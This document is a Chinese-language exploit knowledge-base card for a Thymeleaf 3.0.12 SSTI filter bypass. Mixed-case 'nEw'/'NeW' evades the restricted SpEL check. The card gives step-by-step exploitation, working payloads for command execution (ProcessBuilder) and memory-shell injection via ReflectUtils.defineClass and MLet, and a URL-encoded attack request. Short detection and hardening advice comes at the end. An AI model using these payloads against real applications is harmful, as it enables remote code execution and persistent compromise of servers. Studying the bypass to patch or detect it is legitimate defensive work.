---
id: web-java-expression-spel-thymeleaf-312-new-keyword-case-bypass
title: Thymeleaf 3.0.12 受限 SpEL 的 new 关键字大小写绕过：nEw/NeW 骗过 containsSpELInstantiationOrStatic
type: scenario
domain: web
path: web/java/expression/spel
technique: thymeleaf-new-keyword-case-bypass
aliases:
- new 大小写绕过
- nEw 绕过
- NeW 绕过
- containsSpELInstantiationOrStatic 绕过
- Thymeleaf 3.0.12 new 过滤绕过
- SpEL 关键字大小写
tags:
- ssti
- thymeleaf
- spel
- restricted-mode
- filter-bypass
- case-sensitivity
- instantiation
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V810
  verified_at: '2026-11-15T09:32:35+08:00'
  notes: 已对照原文全文与 13 张图核对：原文第 161-169 行明确 containsSpELInstantiationOrStatic 过滤 new，使用 NeW/nEw 大小写绕过（图 11 控制台 inject-success、图 13 命令回显）。版本 3.0.12 为文章题目环境版本，原文未给受影响区间，保持 clear。char[] NEW_ARRAY 小写逐字符与 SpEL equalsIgnoreCase 的内部细节来自 worker 本地字节码核对，本次未复跑；与 T( 空白卡为同一检查函数的不同分支绕过，非同一链。dedup 无跨文重复 pair。
---

## 一句话结论

Thymeleaf 3.0.12 的受限表达式检查 `SpringStandardExpressionUtils.containsSpELInstantiationOrStatic` 按**小写字符序列**逐字符识别 `new` 关键字，而 Spring SpEL 的解析器用 `equalsIgnoreCase` 匹配 `new`；把表达式里的 `new` 写成 `nEw`、`NeW`、`NEW` 等大小写混合形式，过滤器不再命中，SpEL 仍按构造器调用解析并执行，从而在 `T(` 空白绕过之外恢复对象实例化能力。

## 原理

- **过滤方（Thymeleaf 3.0.12）**：`StandardExpressionExecutionContext.RESTRICTED` 下求值 `__${...}__` 预处理表达式时，`SPELVariableExpressionEvaluator.getExpression` 调用 `SpringStandardExpressionUtils.containsSpELInstantiationOrStatic(expression)`。该函数从字符串末尾向前扫描：
  - 维护静态 `char[] NEW_ARRAY`（长度为 `NEW_LEN`）逐字符比较 `expression.charAt(i) == NEW_ARRAY[k]`，即只认小写 `n`、`e`、`w` 三个字符；
  - 要求识别到的 `new` 后面紧跟空白（或已到末尾）、前面不是 Java 标识符字符，才判定为关键字返回 true；
  - `char` 直接比较是大小写敏感的，`N`、`E`、`W` 任一字符大小写不同都不会命中。
  已对 thymeleaf-spring5 3.0.12.RELEASE 的字节码核对上述逐字符比较逻辑。
- **解析方（Spring SpEL）**：`InternalSpelExpressionParser.maybeEatConstructorReference()` 以 `peekIdentifierToken("new")` 判断构造器调用，而 `peekIdentifierToken` 的实现是 `expectedText.equalsIgnoreCase(token.stringValue())`，因此 SpEL 把 `new`、`NeW`、`nEw`、`NEW` 一律当作构造器关键字。已在 spring-expression 5.3.12 字节码中确认 `String.equalsIgnoreCase` 调用。
- **为什么成立**：这是「过滤器做大小写敏感的字符串扫描、解析器做大小写不敏感的语法识别」的解析差异。过滤只针对字面的 `T(`/`new ` 样式，不遍历 AST；只要关键字字形改变而语义不变，检查就失效。
- 同一函数里的 `T(` 静态访问检查同样只按字符相邻关系匹配，可用 `T (`（`T` 与 `(` 间加空白）绕过，两者可组合：`T (java.lang.Runtime)` 负责静态方法，`nEw ...` 负责构造实例。

## 触发条件

- 使用 Thymeleaf 3.0.12.RELEASE / thymeleaf-spring5 3.0.12.RELEASE（该版本包含 `containsSpELInstantiationOrStatic`），且存在受控的受限表达式求值入口：视图名 `__${...}__::x` 预处理、片段表达式、模板内 `__${...}__` 等。
- 表达式需要调用构造器（`new SomeClass(...)`），且 `T(`/`new` 过滤确认生效（朴素载荷报 `Instantiation of new objects and access to static classes is forbidden`）。
- SpEL 版本对 `new` 关键字大小写不敏感（已在 spring-expression 5.3.12 核对；更老/更新版本需先验证）。
- 目标没有额外的 AST 级白名单/自定义沙箱（只依赖 Thymeleaf 自带的字符串检查）。

## 利用步骤

1. 确认版本与报错：向视图名注入 `__${T(java.lang.Runtime).getRuntime().exec("id")}__::x`，若返回 `Instantiation of new objects and access to static classes is forbidden`，说明命中 Thymeleaf 3.0.12 检查。
2. 先处理静态访问：把每个 `T(` 写成 `T (`（空格也可换成 `%0a`/`%09`）。
3. 把每个 `new` 关键字改成大小写混合形式，如 `nEw java.util.ArrayList()`、`NeW java.net.URL(...)`；关键字后的空白保留，保证 SpEL 词法正常。
4. 组合成完整表达式放入注入点（视图名场景还需配合 URI 分号绕过第一道 `checkViewNameNotInRequest`）。
5. 观察命令执行或类实例化副作用（写文件、DNS 外带、内存马注册等）；失败时逐项检查 `T (` 与 `nEw` 是否都改写到位。

## PoC

文章最终载荷中的实例化部分（`<URL_SAFE_BASE64>` 为恶意类字节的 URL-safe Base64）：

```text
__${T (org.springframework.cglib.core.ReflectUtils).defineClass("SpringRequestMappingMemshell",T (org.springframework.util.Base64Utils).decodeFromUrlSafeString("<URL_SAFE_BASE64>"),nEw javax.management.loading.MLet(NeW java.net.URL("http","127.0.0.1","1.txt"),T (java.lang.Thread).currentThread().getContextClassLoader())).doInject(...)}__::main.x
```

最小构造器验证（不依赖静态访问）：

```text
__${nEw java.lang.ProcessBuilder("id").start()}__::x
```

URL 编码后放入路径（文章环境）：

```http
GET /doc/;/__$%7BT%20(org.springframework.cglib.core.ReflectUtils).defineClass(%22SpringRequestMappingMemshell%22,...)%7D__::main.x HTTP/1.1
Host: target:8080
```

## 变体与关联

- 变体：`nEw`、`NeW`、`NEW`、`New` 等任意大小写组合；关键是破坏过滤器的全小写逐字符匹配，同时保持 SpEL 的 `equalsIgnoreCase` 语义。
- 关联：[[web-java-expression-spel-thymeleaf-312-typestatic-whitespace-bypass]] 是同一函数中 `T(` 检测的空白绕过；本卡负责 `new` 检测的大小写绕过，两者常在同一条载荷中同时出现。
- 关联：[[web-java-expression-spel-thymeleaf-312-viewname-check-semicolon-bypass]] 是视图名入口的第一道 URI 分号绕过，与本卡串联后才能从 URL 路径完成 RCE。
- 变体（失败时）：若目标版本的 SpEL 也改成大小写敏感匹配，可改用反射链构造对象（`''.getClass().forName(...)`、`getConstructor(...).newInstance(...)`），见 [[web-java-expression-spel-restricted-reflection-memshell]]。

## 检测与防御

- 修复：检查前先 `toLowerCase()` 归一化，或直接用 SpEL AST 遍历，检查 `ConstructorReference` 节点，而非扫描原始字符串；升级到不再使用字符串黑名单的 Thymeleaf/thymeleaf-spring 版本。
- 检测：WAF/日志中出现 `nEw`、`NeW`、`NEW`、`nEW` 等大小写混合的 SpEL 关键字，或关键字与 `(`/空白 的组合（如 `nEw javax`）时告警；关注 `Instantiation of new objects and access to static classes is forbidden` 异常前后的请求。
- 加固：受限上下文只暴露必要变量与函数；模板目录只读；彻底禁用 `T()`/`new` 时使用自定义 `StandardEvaluationContext` 与 AST 级校验。
